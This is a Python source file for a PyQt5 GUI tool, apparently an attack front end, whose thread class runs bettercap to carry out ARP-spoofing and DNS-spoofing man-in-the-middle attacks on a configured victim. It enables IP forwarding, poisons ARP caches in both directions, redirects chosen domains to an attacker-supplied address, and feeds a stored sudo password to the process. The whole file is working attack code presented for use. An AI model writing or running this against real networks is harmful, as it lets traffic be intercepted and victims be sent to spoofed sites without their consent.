import os
import re
import shutil
import signal
import subprocess
import time
from PyQt5.QtCore import QThread, pyqtSignal

BETTERCAP_AVAILABLE = bool(shutil.which("bettercap"))


class AttackThread(QThread):
    log_signal = pyqtSignal(str)

    def __init__(self, parent=None):
        super().__init__()
        self.parent     = parent
        self.attack_type = None
        self.process    = None
        self._running   = False

    # ------------------------------------------------------------------ #
    #  Entry point                                                         #
    # ------------------------------------------------------------------ #
    def run(self):
        self._running = True
        if self.attack_type == "arp_spoof":
            self._arp_spoof_attack()
        elif self.attack_type == "dns_spoof":
            self._dns_spoof_attack()

    # ------------------------------------------------------------------ #
    #  Helpers                                                             #
    # ------------------------------------------------------------------ #
    def _validate_config(self, config):
        ip_re = re.compile(r"^(\d{1,3}\.){3}\d{1,3}$")
        for field in ("victim_ip", "router_ip"):
            val = config.get(field, "")
            if not ip_re.match(val):
                self.log_signal.emit(
                    f"[sys.log] [err] Invalid {field}: '{val}' — check Config tab"
                )
                return False
        if not config.get("interface", "").strip():
            self.log_signal.emit("[sys.log] [err] Interface is empty — check Config tab")
            return False
        return True

    def _enable_ip_forward(self):
        """Enable kernel IP forwarding so intercepted packets are relayed."""
        try:
            result = subprocess.run(
                ["sysctl", "-w", "net.ipv4.ip_forward=1"],
                capture_output=True, text=True
            )
            if result.returncode == 0:
                self.log_signal.emit("[sys.log] [inf] [kernel] ip_forward enabled ✓")
            else:
                self.log_signal.emit(
                    "[sys.log] [war] [kernel] Could not enable ip_forward — "
                    "run: sudo sysctl -w net.ipv4.ip_forward=1"
                )
        except FileNotFoundError:
            self.log_signal.emit("[sys.log] [war] [kernel] sysctl not found — ip_forward not set")

    def _restore_arp(self, config):
        """Send gratuitous ARPs to restore victim's cache after attack stops."""
        self.log_signal.emit("[sys.log] [inf] [arp.spoof] restoring ARP cache on victim...")
        try:
            subprocess.run(
                [
                    "arping", "-c", "5", "-I", config["interface"],
                    "-S", config["router_ip"], config["victim_ip"]
                ],
                capture_output=True, timeout=10
            )
        except Exception:
            pass  # arping optional; bettercap also does cleanup on SIGTERM

    def _run_bettercap(self, eval_str, attack_name, config):
        """Launch bettercap with the given eval string and stream its output."""
        self.log_signal.emit(f"🚀 {attack_name} STARTED")

        # Build command — password piped via stdin avoids shell history leakage
        cmd = [
            "sudo", "-S", "bettercap",
            "-iface", config["interface"],
            "-eval", eval_str
        ]

        try:
            self.process = subprocess.Popen(
                cmd,
                stdin=subprocess.PIPE,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                preexec_fn=os.setsid
            )
            # Send sudo password once
            if config.get("sudo_password"):
                self.process.stdin.write(config["sudo_password"] + "\n")
                self.process.stdin.flush()
            self.process.stdin.close()

            while self._running:
                line = self.process.stdout.readline()
                if line == "" and self.process.poll() is not None:
                    break
                if line:
                    self.log_signal.emit(line.rstrip())

            rc = self.process.wait()
            if rc and not (not self._running):
                self.log_signal.emit(f"[sys.log] [war] bettercap exited with code {rc}")

        except PermissionError:
            self.log_signal.emit(
                "[sys.log] [err] Permission denied — make sure sudo password is correct"
            )
        except FileNotFoundError:
            self.log_signal.emit(
                "[sys.log] [err] bettercap not found — install it: sudo apt install bettercap"
            )
        except Exception as e:
            self.log_signal.emit(f"[sys.log] [err] Unexpected error: {e}")
        finally:
            self.log_signal.emit(f"✅ {attack_name} FINISHED")

    # ------------------------------------------------------------------ #
    #  ARP Spoof                                                           #
    #  FIX: fullduplex=true, net.probe waits, ip_forward enabled          #
    # ------------------------------------------------------------------ #
    def _arp_spoof_attack(self):
        config = self.parent.load_config()
        if not self._validate_config(config):
            return

        self._enable_ip_forward()

        # fullduplex=true  → poison BOTH victim→router AND router→victim
        # net.probe on     → discover hosts so ARP table is populated first
        # Sleep 3s         → give net.probe time to see the victim before spoofing
        eval_str = (
            f"net.probe on; "
            f"sleep 3; "
            f"set arp.spoof.targets {config['victim_ip']}; "
            f"set arp.spoof.fullduplex true; "
            f"arp.spoof on"
        )

        try:
            self._run_bettercap(eval_str, "ARP Spoof", config)
        finally:
            self._restore_arp(config)

    # ------------------------------------------------------------------ #
    #  DNS Spoof                                                           #
    #  FIX: ARP must run first, domains list from config                  #
    # ------------------------------------------------------------------ #
    def _dns_spoof_attack(self):
        config = self.parent.load_config()
        if not self._validate_config(config):
            return

        self._enable_ip_forward()

        # dns_spoof_domains comes from config (set in DNS tab)
        domains     = config.get("dns_spoof_domains", "*")
        redirect_ip = config.get("dns_redirect_ip", "")

        # If no redirect IP configured, warn and use attacker's iface IP
        if not redirect_ip:
            self.log_signal.emit(
                "[sys.log] [war] [dns.spoof] No redirect IP set — "
                "victims will be redirected to this machine's interface IP"
            )

        eval_parts = [
            # Step 1: Get MITM position first via ARP
            f"set arp.spoof.targets {config['victim_ip']}",
            "set arp.spoof.fullduplex true",
            "arp.spoof on",
            "sleep 2",
            # Step 2: Configure DNS spoof
            f"set dns.spoof.domains {domains}",
            "set dns.spoof.all true",
        ]
        if redirect_ip:
            eval_parts.append(f"set dns.spoof.address {redirect_ip}")
        eval_parts.append("dns.spoof on")

        eval_str = "; ".join(eval_parts)

        try:
            self._run_bettercap(eval_str, "DNS Spoof", config)
        finally:
            self._restore_arp(config)

    # ------------------------------------------------------------------ #
    #  Stop — clean shutdown + ARP restore                                 #
    # ------------------------------------------------------------------ #
    def stop_attack(self):
        self._running = False
        if self.process and self.process.poll() is None:
            try:
                pgid = os.getpgid(self.process.pid)
                os.killpg(pgid, signal.SIGTERM)
                time.sleep(0.5)
                if self.process.poll() is None:
                    os.killpg(pgid, signal.SIGKILL)
            except (ProcessLookupError, PermissionError, OSError):
                pass
        self.log_signal.emit("🛑 Attack STOPPED")
